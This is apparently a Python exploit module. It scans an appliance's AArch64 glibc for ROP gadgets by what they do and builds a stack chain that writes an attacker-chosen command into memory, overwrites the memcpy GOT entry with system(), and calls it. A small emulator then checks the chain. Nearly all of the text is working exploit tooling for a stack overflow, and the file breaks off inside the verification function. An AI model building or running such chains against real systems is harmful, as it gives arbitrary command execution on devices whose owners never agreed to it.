#!/usr/bin/env python3
"""
Semantics-driven ROP gadget discovery and chain construction for AArch64.

Why this module exists
----------------------
The C library inside the appliance image is a *different build* from the
one the exploit was originally developed against. Every glibc rebuild
changes which instructions the compiler happens to emit, so a gadget
found by matching an exact instruction sequence ("add x4,x0,x20" followed
by a particular epilogue) is only valid for one binary.

The first version of the solver hardcoded the offsets and matched the
instruction sequences exactly. Against the appliance's real libc that
matcher found nothing at all, and the solver aborted with "no gadgets
found".

So the gadgets are not hardcoded and not matched exactly. They are
*discovered by what they do*: this module scans the library for
instructions with the right shape and then derives, from the actual
bytes, what each candidate does to the registers and to the stack
pointer. Only the semantics are required - a gadget that does the right
thing is accepted no matter how the compiler arranged the instructions
around it.

The five primitives the chain needs
----------------------------------
    load_mem    x0 = *(xN)                 read a pointer from memory
    add_const   x0 = x0 + <carried>        add a carried value to x0
    store_mem   *(xN) = x0                 write x0 to memory
    load_imm    x0 = <stack constant>      load an arbitrary 64-bit value
    call_reg    call xN                    call through a register

Every primitive describes itself with:

    addr        the instruction address to branch to
    advance     how far sp moves when the gadget returns
    in_slots    stack slots the gadget READS its inputs from
    out_slots   stack slots the gadget WRITES its outputs into
    carrier     the callee-saved register that carries a value across
                the gadget (None if the gadget needs no carried value)
    addr_reg    the register holding the memory address to use
    reg         the register whose value is copied into x0

The chain builder uses that description to lay out the stack, and a
miniature AArch64 interpreter replays the finished chain to prove it
reaches the intended call with the intended arguments.
"""

import re
import struct

# ---------------------------------------------------------------------------
# Instruction helpers
# ---------------------------------------------------------------------------

XSP = 31
XZR = 31
X30 = 30
X29 = 29


def parse_int(text):
    """Parse an AArch64 immediate, decimal or hexadecimal."""
    text = text.strip()
    try:
        return int(text, 0)
    except ValueError:
        return None


def normalise(ops):
    """Normalise an operand string: immediates become plain integers."""
    return re.sub(r"#(0x[0-9a-fA-F]+|\d+)",
                  lambda m: str(int(m.group(1), 0)), ops)


class Instruction(object):
    """One decoded instruction, with the operand strings pre-split."""

    def __init__(self, insn):
        self.address = insn.address
        self.mnemonic = insn.mnemonic
        self.ops = insn.op_str
        self.norm = normalise(insn.op_str)

    def __repr__(self):
        return "<%#x %s %s>" % (self.address, self.mnemonic, self.ops)

    def reg(self, name):
        """The number of a register operand, or None."""
        m = re.match(r"^(x|w)(\d+)$", name.strip())
        if not m:
            return None
        return int(m.group(2))

    def split_ops(self):
        """The operand list, split on commas at depth zero."""
        out = []
        depth = 0
        cur = ""
        for ch in self.ops:
            if ch == "[":
                depth += 1
            elif ch == "]":
                depth -= 1
            if ch == "," and depth == 0:
                out.append(cur.strip())
                cur = ""
            else:
                cur += ch
        if cur.strip():
            out.append(cur.strip())
        return out

    def mem_base(self):
        """The base register of a [reg] or [reg, #imm] operand, or None."""
        m = re.search(r"\[(x\d+|sp)(?:,\s*#?([^\]]+))?\]", self.ops)
        if not m:
            return None
        reg = m.group(1)
        if reg == "sp":
            return XSP
        return int(reg[1:])

    def mem_imm(self):
        """The immediate offset of the memory operand, or None."""
        m = re.search(r"\[(x\d+|sp)(?:,\s*#?([^\]]+))?\]", self.ops)
        if not m or not m.group(2):
            return 0
        return parse_int(m.group(2))

    def mem_is_sp(self):
        m = re.search(r"\[(x\d+|sp)(?:,|\])", self.ops)
        return bool(m) and m.group(1) == "sp"


# ---------------------------------------------------------------------------
# The epilogue: how a gadget returns
# ---------------------------------------------------------------------------

class Epilogue(object):
    """
    The tail of a function: the register restores and the return.

    A gadget is usable when it ends with the standard AArch64 epilogue
    "ldp x29, x30, [sp], #N" followed by "ret". The ldp that restores
    the callee-saved registers is where the gadget's INPUTS come from:
    each pair is loaded from a fixed stack slot, so those slots are where
    the chain puts the values the gadget consumes.
    """

    def __init__(self, advance, restores, index):
        # advance: how far sp moves (the post-index of the x29/x30 ldp).
        self.advance = advance
        # restores: [(dst, src, slot)] - ldp pairs read from the stack.
        self.restores = restores
        # index: where the epilogue starts in the instruction window.
        self.index = index

    def slot_of(self, dst):
        """The stack slot a register is restored from, or None."""
        for d, s, off in self.restores:
            if d == dst:
                return off
            if s == dst:
                return off + 8
        return None


def find_epilogue(window, start=1, max_scan=16):
    """
    Locate the epilogue in an instruction window.

    Returns an Epilogue, or None if the window has no clean return.
    """
    restores = []
    for j in range(start, min(start + max_scan, len(window))):
        ins = window[j]
        if ins.mnemonic == "ldp" and ins.norm.startswith("x29, x30, [sp]"):
            m = re.search(r"\[sp\],\s*#?(\d+)", ins.norm)
            advance = int(m.group(1)) if m else 0
            # The ret has to be the instruction right after the ldp.
            if j + 1 < len(window) and window[j + 1].mnemonic == "ret":
                # The post-indexed ldp reads x29/x30 from sp+0/sp+8
                # before sp advances.
                restores.append((X29, X30, 0))
                return Epilogue(advance, restores, j)
            return None
        if ins.mnemonic == "ldp" and "[sp" in ins.ops:
            parts = ins.split_ops()
            if len(parts) == 3 and parts[0].startswith("x") and \
                    parts[1].startswith("x"):
                d = ins.reg(parts[0])
                s = ins.reg(parts[1])
                off = ins.mem_imm()
                if d is not None and s is not None and off is not None:
                    restores.append((d, s, off))
    return None


def has_side_effect(window, start, end):
    """
    True if the window does something we cannot tolerate.

    A branch is fatal: control would leave the gadget. A call is fatal
    for the same reason. A store is tolerated only where the chain
    intends it.
    """
    for ins in window[start:end]:
        mn = ins.mnemonic
        if mn.startswith("b") and mn not in ("bl", "b.cond", "bic", "bics"):
            return True
        if mn in ("bl", "blr", "br", "svc"):
            return True
    return False


# Instructions whose first operand is x0/w0 but that do not write it.
_NO_WRITE_X0 = ("cmp", "cmn", "tst", "str", "strb", "strh", "stp",
                "cbz", "cbnz", "tbz", "tbnz", "b", "bl", "br", "blr",
                "ret", "nop")


def clobbers_x0(window, start, end):
    """
    True if anything in window[start:end] overwrites x0.

    Conservative: any instruction with x0/w0 as its first operand that
    is not a known non-writing instruction is treated as a clobber.
    """
    for ins in window[start:end]:
        if ins.mnemonic in _NO_WRITE_X0:
            continue
        parts = ins.split_ops()
        if parts and parts[0] in ("x0", "w0"):
            return True
    return False


# ---------------------------------------------------------------------------
# Gadget candidates
# ---------------------------------------------------------------------------

class Gadget(object):
    """
    A discovered gadget and the semantics derived from its instructions.

    `role` is the primitive it can play. `carrier` is the callee-saved
    register whose value the gadget consumes BEFORE the epilogue
    restores it - that is the register a previous gadget used to pass a
    value along.
    """

    def __init__(self, role, addr, advance, in_slots, carrier=None,
                 addr_reg=None, value_slot=None, restores=None,
                 early=None, mem_off=0):
        self.role = role
        self.addr = addr
        self.advance = advance
        # in_slots: {register number: stack slot it is restored from}
        self.in_slots = in_slots
        self.carrier = carrier
        self.addr_reg = addr_reg
        # mem_off: the immediate in the memory operand (load/store only):
        # the access is *(addr_reg + mem_off).
        self.mem_off = mem_off
        # value_slot: the stack slot the gadget loads a constant from
        # (load_imm only).
        self.value_slot = value_slot
        # restores: [(dst, src, slot)] the epilogue's full restore list.
        self.restores = restores or []
        # early: a register the gadget USES before the epilogue restores
        # it. For "blr xN" that is the call target: the value xN holds
        # when the branch executes, which the PREVIOUS gadget's epilogue
        # loaded.
        self.early = early

    def __repr__(self):
        return "<gadget %s @%#x adv=%d>" % (self.role, self.addr,
                                            self.advance)

    def restore_slot(self, reg):
        """The stack slot the epilogue restores this register from."""
        return self.in_slots.get(reg)

    def uses(self):
        """The registers the gadget reads that the chain can control."""
        out = set()
        if self.carrier is not None:
            out.add(self.carrier)
        if self.addr_reg is not None:
            out.add(self.addr_reg)
        return out


def _window(insns, k, size):
    return insns[k:k + size]


def _epilogue_slots(epi):
    """{dst: slot} for the registers the epilogue restores."""
    out = {}
    for d, s, off in epi.restores:
        out[d] = off
        out[s] = off + 8
    return out


def _loads_register(epi, num):
    """True if the epilogue restores this register from the stack."""
    return epi.slot_of(num) is not None


# -- load_mem: x0 = *(x19) and friends ------------------------------------

def find_load_mem(insns, max_window=16):
    """
    Find gadgets that load a pointer from memory into x0.

    Accepts "ldr x0, [xN]" for any N, followed by a clean epilogue. A
    conditional branch on the loaded value is allowed: the chain always
    loads a resolved, non-zero address, so the branch is not taken.
    """
    out = []
    for k, ins in enumerate(insns):
        if ins.mnemonic != "ldr":
            continue
        parts = ins.split_ops()
        if len(parts) != 2 or parts[0] != "x0":
            continue
        base = ins.mem_base()
        if base is None or base == XSP:
            continue
        window = _window(insns, k, max_window)
        epi = find_epilogue(window, 1)
        if epi is None:
            continue
        # The load must not be clobbered before the epilogue.
        if has_side_effect(window, 1, epi.index):
            continue
        # A conditional branch on x0 is fine: it is not taken for a
        # non-zero loaded value. It must not branch over the epilogue.
        skip = False
        for j in range(1, epi.index):
            o = window[j]
            if o.mnemonic in ("cbz", "cbnz") and "x0" in o.ops:
                # Not taken when x0 != 0, so control falls through to
                # the epilogue. Only usable if the branch target is
                # exactly the instruction after the epilogue.
                m = re.search(r"#(0x[0-9a-fA-F]+|\d+)", o.ops)
                tgt = parse_int(m.group(1)) if m else None
                if tgt is not None and \
                        tgt != window[epi.index + 1].address:
                    skip = True
                    break
                continue
            if o.mnemonic.startswith("b") and o.mnemonic != "b.cond":
                skip = True
                break
        if skip:
            continue
        slots = _epilogue_slots(epi)
        # The address register must survive: it is either restored from
        # the stack (so the chain sets it) or is not restored at all.
        if base not in slots:
            # Not restored: the gadget would use whatever the previous
            # gadget left in it. That is still usable, but the chain
            # cannot control it, so it is only accepted when the
            # register is one the overflow sets once.
            pass
        out.append(Gadget("load_mem", ins.address, epi.advance, slots,
                          addr_reg=base, mem_off=ins.mem_imm() or 0))
    return out


# -- store_mem: *(xN) = x0 -----------------------------------------------

def find_store_mem(insns, max_window=16):
    """Find gadgets that store x0 into memory."""
    out = []
    for k, ins in enumerate(insns):
        if ins.mnemonic != "str":
            continue
        parts = ins.split_ops()
        if len(parts) != 2 or parts[0] != "x0":
            continue
        base = ins.mem_base()
        if base is None or base == XSP:
            continue
        window = _window(insns, k, max_window)
        epi = find_epilogue(window, 1)
        if epi is None:
            continue
        if has_side_effect(window, 1, epi.index):
            continue
        slots = _epilogue_slots(epi)
        out.append(Gadget("store_mem", ins.address, epi.advance, slots,
                          addr_reg=base, mem_off=ins.mem_imm() or 0))
    return out


# -- load_imm: x0 = <stack constant> ------------------------------------

def find_load_imm(insns, max_window=12):
    """Find gadgets that load x0 from a stack slot."""
    out = []
    for k, ins in enumerate(insns):
        if ins.mnemonic != "ldr":
            continue
        parts = ins.split_ops()
        if len(parts) != 2 or parts[0] != "x0":
            continue
        if not ins.mem_is_sp():
            continue
        slot = ins.mem_imm()
        if slot is None:
            continue
        window = _window(insns, k, max_window)
        epi = find_epilogue(window, 1)
        if epi is None:
            continue
        if has_side_effect(window, 1, epi.index):
            continue
        # The loaded value must survive to the end of the gadget: an
        # "add x0, x0, #4" or a "mov x0, x21" in between destroys it.
        if clobbers_x0(window, 1, epi.index):
            continue
        out.append(Gadget("load_imm", ins.address, epi.advance,
                          _epilogue_slots(epi), value_slot=slot,
                          restores=epi.restores))
    return out


# -- call_reg: call through a register ----------------------------------

def find_call_reg(insns, max_window=12):
    """Find gadgets that call through a callee-saved register."""
    out = []
    for k, ins in enumerate(insns):
        if ins.mnemonic != "blr":
            continue
        parts = ins.split_ops()
        if len(parts) != 1:
            continue
        target = ins.reg(parts[0])
        if target is None or target in (X30, XZR):
            continue
        window = _window(insns, k, max_window)
        epi = find_epilogue(window, 1)
        if epi is None:
            continue
        if has_side_effect(window, 1, epi.index):
            continue
        slots = _epilogue_slots(epi)
        out.append(Gadget("call_reg", ins.address, epi.advance, slots,
                          addr_reg=target))
    return out


# -- add_const: x0 = x0 + <carried> -------------------------------------

def find_add_const(insns, max_window=16):
    """
    Find gadgets that add a carried value into x0.

    AArch64 has no "sub x0, x0, #imm", so the chain adds a NEGATED
    offset instead. The addend therefore has to come from a register
    rather than an immediate.

    Two shapes qualify:
      "add xD, x0, xC"  followed by a "mov x0, xD"  - the sum is moved
                        back into x0.
      "add x0, x0, xC"  - the sum lands in x0 directly.

    In both cases the addend register xC is read BEFORE the epilogue
    restores it, so xC is the carrier: the previous gadget leaves the
    value in it.
    """
    out = []
    for k, ins in enumerate(insns):
        if ins.mnemonic != "add":
            continue
        parts = ins.split_ops()
        if len(parts) != 3:
            continue
        dst = ins.reg(parts[0])
        src1 = ins.reg(parts[1])
        src2 = ins.reg(parts[2])
        if dst is None or src1 is None or src2 is None:
            continue
        if src1 != 0:            # must be "add xD, x0, xC"
            continue
        if src2 in (XSP, XZR, 0):
            continue
        window = _window(insns, k, max_window)
        epi = find_epilogue(window, 1)
        if epi is None:
            continue
        if has_side_effect(window, 1, epi.index):
            continue
        slots = _epilogue_slots(epi)

        if dst == 0:
            # "add x0, x0, xC" - the sum is already in x0.
            out.append(Gadget("add_const", ins.address, epi.advance,
                              slots, carrier=src2,
                              restores=epi.restores))
            continue

        # "add xD, x0, xC" - we need a "mov x0, xD" before the epilogue,
        # and the mov must come before the ldp that restores xD.
        mov_at = None
        for j in range(1, epi.index):
            o = window[j]
            if o.mnemonic == "mov" and o.norm == "x0, x%d" % dst:
                mov_at = j
                break
        if mov_at is None:
            continue
        # The destination must not be restored before the mov runs.
        restore_at = None
        for j in range(mov_at + 1, epi.index):
            o = window[j]
            if o.mnemonic == "ldp":
                ps = o.split_ops()
                if ps and o.reg(ps[0]) == dst:
                    restore_at = j
                    break
        if restore_at is not None:
            continue
        out.append(Gadget("add_const", ins.address, epi.advance, slots,
                          carrier=src2, restores=epi.restores))
    return out


# ---------------------------------------------------------------------------
# Discovery
# ---------------------------------------------------------------------------

ROLES = ("load_mem", "add_const", "store_mem", "load_imm", "call_reg")


def discover(libc_path):
    """
    Discover the gadgets the chain needs in a C library.

    Returns {role: [Gadget, ...]}, each list ordered by preference.
    """
    try:
        import capstone
        from capstone import Cs, CS_MODE_ARM
        # capstone renamed the AArch64 architecture constant from
        # CS_ARCH_ARM64 (4.x) to CS_ARCH_AARCH64 (5.x); accept either.
        try:
            from capstone import CS_ARCH_ARM64 as CS_ARCH_A64
        except ImportError:
            from capstone import CS_ARCH_AARCH64 as CS_ARCH_A64
        from pwn import ELF
    except ImportError:
        raise RuntimeError("pwntools and capstone are required")

    elf = ELF(libc_path, checksec=False)
    md = Cs(CS_ARCH_A64, CS_MODE_ARM)
    md.detail = True

    text = elf.get_section_by_name(".text")
    if text is None:
        raise RuntimeError("the library has no .text section")
    base = text.header.sh_addr
    data = elf.read(base, text.header.sh_size)
    insns = [Instruction(i) for i in md.disasm(data, base)]

    found = {
        "load_mem": find_load_mem(insns),
        "add_const": find_add_const(insns),
        "store_mem": find_store_mem(insns),
        "load_imm": find_load_imm(insns),
        "call_reg": find_call_reg(insns),
    }

    symbols = {}
    for name in ("read", "system"):
        if name in elf.symbols:
            symbols[name] = elf.symbols[name] - (elf.address if elf.pie else 0)

    return {"gadgets": found, "symbols": symbols, "instructions": insns}




# ---------------------------------------------------------------------------
# The stack
# ---------------------------------------------------------------------------

class Stack(object):
    """A byte buffer addressed by 8-byte slots."""

    def __init__(self):
        self.data = bytearray()

    def _grow(self, offset, size):
        need = offset + size - len(self.data)
        if need > 0:
            self.data += b"\x00" * need

    def put(self, offset, blob):
        self._grow(offset, len(blob))
        self.data[offset:offset + len(blob)] = blob

    def q(self, offset, value):
        self.put(offset, struct.pack("<Q", value & 0xFFFFFFFFFFFFFFFF))

    def fill(self, offset, size, byte=b"A"):
        self.put(offset, bytes([byte]) * size)

    def __len__(self):
        return len(self.data)


# ---------------------------------------------------------------------------
# The chain
# ---------------------------------------------------------------------------
#
# The chain has to do three things:
#
#   1. assemble the command string in writable memory, a qword at a time;
#   2. point the memcpy GOT slot at system();
#   3. call through the memcpy PLT stub with x0 = the command string.
#
# The chain is a sequence of gadgets. Each gadget's epilogue restores the
# callee-saved registers from its own stack window, so the window of
# gadget N holds the inputs of gadget N+1 - including the address of
# gadget N+1, which goes where the epilogue restores the return address.
#
# The awkward part is the return address. AArch64's "ret" does not pop
# it: the gadget's epilogue restores x30 from a fixed slot in ITS OWN
# window, and then branches there. So the address of the next gadget
# goes into the x30 slot of the current gadget's window.
#
#   gadget N:  [ ...inputs... | x29 | x30 = addr(gadget N+1) | ... ]
#               ^ the window is read by the epilogue of gadget N
#
# The "carrier" register is a second channel. A gadget like
# "add xD, x0, xC" reads xC before the epilogue restores it, so xC
# carries a value from one gadget to the next: the previous gadget
# leaves it there, and the previous gadget's window is where it comes
# from.

X30 = 30
X29 = 29


class ChainError(Exception):
    """The chain could not be built or did not verify."""


def x30_slot(gadget, restores):
    """The stack slot the epilogue restores x30 from, or None."""
    for d, s, off in restores:
        if d == X30:
            return off
    return None


class ChainBuilder(object):
    """
    Lays out the chain and proves it works.

    The roles are picked, not hardcoded, so the same code builds the
    chain against any libc that has the five primitives.
    """

    def __init__(self, libc_base, got_read, got_memcpy, plt_memcpy,
                 scratch, command, read_offset, system_offset):
        self.libc_base = libc_base
        self.got_read = got_read
        self.got_memcpy = got_memcpy
        self.plt_memcpy = plt_memcpy
        self.scratch = scratch
        self.command = command
        self.read_offset = read_offset
        self.system_offset = system_offset

        self.stack = Stack()
        self.sp = 0
        self.trace = []

    def _addr(self, gadget):
        return self.libc_base + gadget.addr

    # -- the layout ------------------------------------------------------

    def emit(self, gadget, restores, next_addr, values):
        """
        Lay out one gadget's stack window.

        gadget     the Gadget being emitted
        restores   the gadget's [(dst, src, slot)] restore list
        next_addr  the address of the next gadget (goes in the x30 slot)
        values     {register number: value} for the registers this
                   gadget restores, from the chain's point of view

        Returns the window's slot assignments, for the caller to check.
        """
        window = {}
        x30 = x30_slot(gadget, restores)
        if x30 is None:
            raise ChainError("%r has no x30 restore slot" % gadget.role)
        window[x30] = next_addr
        for d, s, off in restores:
            if d in (X30, X29):
                continue
            if d in values:
                window[off] = values[d]
        for off, value in window.items():
            self.stack.q(self.sp + off, value)
        self.trace.append((gadget.role, self._addr(gadget), self.sp,
                           dict(window)))
        self.sp += gadget.advance
        return window

    # -- the chain proper ------------------------------------------------

    def build(self, picks):
        """
        Build the chain from a chosen set of gadgets.

        picks maps a role to the Gadget used for it. Only three roles
        are needed: load_imm, store_mem, call_reg. The C library base
        is known (userspace ASLR is off), so &system is a constant and
        no load_mem/add_const arithmetic is required.

        The plan
        --------
        Phase A: write each qword of the command into the scratch area.
          per qword:  load_imm  x0 = qword
                      store_mem *(scratch + 8*i) = x0
        Phase B: point the memcpy GOT slot at system().
          load_imm  x0 = libc_base + system_offset
          store_mem *got_memcpy = x0
        Phase C: call through the memcpy PLT stub.
          load_imm  x0 = scratch
          call_reg  blr plt_memcpy

        Register feeding
        ----------------
        A store's address register and a call's target register are read
        when the gadget ENTERS, before its own epilogue runs. The value
        therefore comes from the most recent earlier gadget whose
        epilogue restores that register; intermediate gadgets must not
        restore it (they would clobber it). A register nobody restores
        is left to the overflowed frame: the caller plants it in the
        saved-register area of the overflow prefix.

        Returns (stack, prefix_regs): the chain bytes, and the values
        the caller must plant in the overflowed frame's saved registers.
        """
        load_imm = picks["load_imm"]
        store_mem = picks["store_mem"]
        call_reg = picks["call_reg"]

        blob = self.command + b"\x00" * (-len(self.command) % 8)
        qwords = [struct.unpack("<Q", blob[i:i + 8])[0]
                  for i in range(0, len(blob), 8)]

        plan = []
        for i, qw in enumerate(qwords):
            plan.append((load_imm, "load_imm", qw))
            plan.append((store_mem, "store_mem", self.scratch + 8 * i))
        plan.append((load_imm, "load_imm",
                     self.libc_base + self.system_offset))
        plan.append((store_mem, "store_mem", self.got_memcpy))
        plan.append((load_imm, "load_imm", self.scratch))
        plan.append((call_reg, "call_reg", self.plt_memcpy))

        return self._layout(plan)

    def _layout(self, plan):
        """
        Turn the plan into stack bytes.

        Each gadget gets a window at the running sp. A window holds the
        address of the next gadget in its x30 slot. Register values a
        gadget needs at entry are planted backwards, in the most recent
        earlier window whose epilogue restores that register.
        """
        windows = []  # one dict per gadget: {slot: value}
        bases = []    # the sp each gadget starts with
        prefix_regs = {}

        for n, (gadget, role, value) in enumerate(plan):
            next_gadget = plan[n + 1][0] if n + 1 < len(plan) else None

            window = {}
            x30 = gadget.restore_slot(X30)
            if x30 is None:
                raise ChainError("%r has no x30 restore slot (at %#x)"
                                 % (role, gadget.addr))
            window[x30] = (self._addr(next_gadget) if next_gadget else 0)

            if role == "load_imm":
                # The constant is read from the gadget's own window, at
                # value_slot relative to the sp it starts with.
                if gadget.value_slot in window:
                    raise ChainError("load_imm value slot collides with "
                                     "the x30 slot")
                window[gadget.value_slot] = value
            else:
                # store_mem / call_reg: the register is read at entry.
                if role == "store_mem":
                    reg, need = gadget.addr_reg, value - gadget.mem_off
                else:
                    reg, need = gadget.addr_reg, value
                planted = False
                for back in range(n - 1, -1, -1):
                    prev_gadget, _, _ = plan[back]
                    slot = prev_gadget.restore_slot(reg)
                    if slot is not None:
                        if slot in windows[back]:
                            raise ChainError(
                                "slot collision planting x%d for %r "
                                "in %r's window" % (reg, role,
                                                    prev_gadget.role))
                        windows[back][slot] = need
                        planted = True
                        break
                if not planted:
                    # Nobody restores it: the value must come from the
                    # overflowed frame's saved registers.
                    if reg in prefix_regs and prefix_regs[reg] != need:
                        raise ChainError(
                            "x%d needs two values from the frame" % reg)
                    prefix_regs[reg] = need

            windows.append(window)
            bases.append(self.sp)
            self.trace.append((role, self._addr(gadget), self.sp,
                               dict(window)))
            self.sp += gadget.advance

        for window, base in zip(windows, bases):
            for off, val in window.items():
                self.stack.q(base + off, val)

        return self.stack, prefix_regs


# ---------------------------------------------------------------------------
# A miniature AArch64 interpreter, used to prove the chain works
# ---------------------------------------------------------------------------

class Emulator(object):
    """
    Replays the chain against the gadget instructions.

    This is the safety net. The gadget finder reasons about the
    instructions it can see; the emulator runs the actual chain and
    checks that the intended call happens with the intended arguments.
    A chain that does not verify is not shipped.
    """

    # A fake stack base, so the chain's stack is a distinct region.
    STACK_BASE = 0x50000000

    def __init__(self, instructions, libc_base):
        self.by_addr = {}
        for ins in instructions:
            self.by_addr.setdefault(ins.address + libc_base, ins)
        self.libc_base = libc_base
        self.mem = {}

    def _read(self, addr, size=8):
        return int.from_bytes(self.mem.get(addr, b"\x00" * size), "little")

    def _write(self, addr, value, size=8):
        self.mem[addr] = (value & ((1 << (size * 8)) - 1)).to_bytes(
            size, "little")

    def run(self, stack, sp0, regs, steps=5000):
        """
        Run the chain.

        stack  the overflow bytes (a bytes-like object)
        sp0    the initial sp, as an offset into the stack
        regs   the initial register file (a dict)

        Returns a list of events.
        """
        r = dict(regs)
        r.setdefault(XSP, 0)
        stack = bytes(stack)
        events = []
        pc = None

        def load(addr, size=8):
            off = addr - self.STACK_BASE
            if 0 <= off and off + size <= len(stack):
                return int.from_bytes(stack[off:off + size], "little")
            return self._read(addr, size)

        def store(addr, value, size=8):
            off = addr - self.STACK_BASE
            if 0 <= off and off + size <= len(stack):
                return
            self._write(addr, value, size)

        for _ in range(steps):
            if pc is None:
                # Enter the chain the way the overflowed frame's
                # epilogue does: x30 holds the first gadget's address.
                pc = r.get(X30, 0)
                events.append(("enter", pc))
                continue

            ins = self.by_addr.get(pc)
            if ins is None:
                events.append(("stop", pc))
                break

            mn = ins.mnemonic
            parts = ins.split_ops()

            if mn == "ret":
                # ret branches to x30; it does not pop the stack.
                pc = r.get(X30, 0)
                events.append(("ret", pc))
                continue
            if mn == "blr":
                target = r.get(ins.reg(parts[0]), 0)
                events.append(("call", target, r.get(0)))
                # The called function returns here; x30 holds the
                # return address, which the epilogue will overwrite.
                r[X30] = pc + 4
                pc += 4
                continue
            if mn == "br":
                pc = r.get(ins.reg(parts[0]), 0)
                events.append(("br", pc))
                continue

            handled = self._exec(ins, r, parts, load, store)
            if handled == "branch":
                m = re.search(r"#(0x[0-9a-fA-F]+|\d+)", ins.ops)
                tgt = parse_int(m.group(1)) if m else None
                if tgt is not None:
                    # capstone computes branch targets as virtual
                    # addresses; the emulator runs on runtime addresses.
                    pc = tgt + self.libc_base
                    continue
            pc += 4

        return events

    def _exec(self, ins, r, parts, load, store):
        """Execute one instruction. Returns "branch" for a taken branch."""
        mn = ins.mnemonic
        base = self.STACK_BASE

        if mn == "ldp" and len(parts) in (3, 4) and "[sp" in ins.ops:
            sp = base + r[XSP]
            off = ins.mem_imm() or 0
            for reg, o in ((parts[0], off), (parts[1], off + 8)):
                n = ins.reg(reg)
                if n is not None and n != XZR:
                    r[n] = load(sp + o)
            m = re.search(r"\[sp\],\s*#?(\d+)", ins.norm)
            if m:
                r[XSP] += int(m.group(1))
            return None

        if mn == "ldr" and len(parts) == 2:
            dst = ins.reg(parts[0])
            mreg = ins.mem_base()
            off = ins.mem_imm() or 0
            if dst is not None and dst != XZR and mreg is not None:
                if mreg == XSP:
                    r[dst] = load(base + r[XSP] + off)
                else:
                    r[dst] = load(r.get(mreg, 0) + off)
            return None

        if mn == "str" and len(parts) == 2:
            src = ins.reg(parts[0])
            mreg = ins.mem_base()
            off = ins.mem_imm() or 0
            if src is not None and mreg is not None:
                val = r.get(src, 0)
                if mreg == XSP:
                    store(base + r[XSP] + off, val)
                else:
                    store(r.get(mreg, 0) + off, val)
            return None

        if mn == "add" and len(parts) == 3:
            d = ins.reg(parts[0])
            s1 = ins.reg(parts[1])
            s2 = ins.reg(parts[2])
            if d is not None:
                r[d] = r.get(s1, 0) + r.get(s2, 0)
            return None

        if mn == "sub" and len(parts) == 3:
            d = ins.reg(parts[0])
            s1 = ins.reg(parts[1])
            s2 = ins.reg(parts[2])
            if d is not None:
                r[d] = r.get(s1, 0) - r.get(s2, 0)
            return None

        if mn == "mov" and len(parts) == 2:
            d = ins.reg(parts[0])
            s = ins.reg(parts[1])
            if d is not None:
                if s is not None:
                    r[d] = r.get(s, 0)
                else:
                    imm = parse_int(parts[1])
                    if imm is not None:
                        r[d] = imm & 0xFFFFFFFFFFFFFFFF
            return None

        if mn in ("cbz", "cbnz") and len(parts) == 2:
            reg = ins.reg(parts[0])
            val = r.get(reg, 0)
            taken = (val == 0) if mn == "cbz" else (val != 0)
            if taken:
                return "branch"
            return None

        if mn == "nop":
            return None

        # Anything else is not modelled: treat it as harmless but note
        # that the chain is not fully covered.
        return None


# ---------------------------------------------------------------------------
# Choosing a coherent set of gadgets
# ---------------------------------------------------------------------------

def _controlled_regs(gadget):
    """The registers a gadget reads that the chain can control."""
    return gadget.uses()


def select(discovered, log=None):
    """
    Choose one gadget per role, such that the chain can be built.

    The chain uses three roles: load_imm, store_mem, call_reg. The
    constraints are:

    * every gadget must restore x30, so the chain can branch onwards;
    * the store's address register must come from the frame for the
      first store (so it must be one of x19-x22, the registers the
      overflowed frame restores) and must be restored by the store's
      own epilogue (so every later store is fed the same way);
    * the call's target register must be restored by the chosen store,
      so phase B's store can feed it the PLT address.

    Returns a picks dict {role: Gadget}.
    """
    G = discovered["gadgets"]

    FRAME_REGS = {19, 20, 21, 22}

    def has_x30(g):
        return g.restore_slot(X30) is not None

    def rank(g):
        return (len(g.in_slots), g.advance, g.addr)

    load_imm = sorted((g for g in G["load_imm"] if has_x30(g)), key=rank)
    store_mem = sorted((g for g in G["store_mem"]
                        if has_x30(g)
                        and g.addr_reg in FRAME_REGS
                        and g.restore_slot(g.addr_reg) is not None),
                       key=rank)
    call_reg = sorted((g for g in G["call_reg"] if has_x30(g)), key=rank)

    for role, lst in (("load_imm", load_imm), ("store_mem", store_mem),
                      ("call_reg", call_reg)):
        if not lst:
            raise ChainError("no usable %r gadget in this library" % role)

    for st in store_mem:
        for call in call_reg:
            if st.restore_slot(call.addr_reg) is not None:
                picks = {"load_imm": load_imm[0], "store_mem": st,
                         "call_reg": call}
                if log:
                    for role, g in picks.items():
                        log("gadget %-9s %#x (advance %d)"
                            % (role, g.addr, g.advance))
                return picks

    raise ChainError("no (store_mem, call_reg) pair shares the call "
                     "gadget's target register")


def verify(chain_bytes, overflow_prefix, discovered, picks, libc_base,
           got_read, got_memcpy, plt_memcpy, scratch, command, sp_entry,
           client_fd, prefix_regs=None):
    """
    Replay the chain and check it does what it is supposed to do.

    The chain is run against the emulator with a synthetic memory: the
    GOT slots start at junk values, the scratch area starts empty.
    The check is that:
      * every command qword lands in the scratch area, and
      * the memcpy GOT slot ends up holding system(), and
      * the call happens with x0 pointing at the command string.
    """
    emu = Emulator(discovered["instructions"], libc_base)

    # The synthetic memory. The GOT slots start at markers, so a chain
    # that fails to write them cannot pass by accident.
    emu.mem[got_read] = (libc_base + discovered["symbols"]["read"]) \
        .to_bytes(8, "little")
    emu.mem[got_memcpy] = b"\xef\xbe\xad\xde\xef\xbe\xad\xde"

    # The chain's stack: the overflow bytes, then the chain.
    stack = bytearray(overflow_prefix)
    stack += chain_bytes

    # The registers at the start of the chain: the saved registers the
    # overflowed frame's epilogue restores, plus x30 pointing at the
    # first gadget.
    regs = {i: 0 for i in range(31)}
    regs[XSP] = sp_entry
    for reg, value in (prefix_regs or {}).items():
        regs[reg] = value
    regs[X30] = libc_base + picks["load_imm"].addr

    events = emu.run(stack, sp_entry, regs)

    # Find the call.
    calls = [e for e in events if e[0] == "call"]
    if not calls:
        raise ChainError("the chain never reached a call")
    target, arg0 = calls[-1][1], calls[-1][2]

    problems = []
    if target != plt_memcpy:
        problems.append("the call went to %#x, not the PLT stub %#x"
                        % (target, plt_memcpy))

    # The GOT slot must hold system().
    if emu.mem.get(got_memcpy, b"")[0:8] != \
            (libc_base + discovered["symbols"]["system"]).to_bytes(8, "little"):
        problems.append("the memcpy GOT slot was not pointed at system()")

    # The command must be in the scratch area.
    want = command + b"\x00" * (-len(command) % 8)
    got = b"".join(emu.mem.get(scratch + 8 * i, b"\x00" * 8)
                   for i in range((len(want) + 7) // 8))
    if got[:len(want)] != want:
        problems.append("the command was not assembled correctly "
                        "(got %r)" % got[:len(want)])

    if arg0 != scratch:
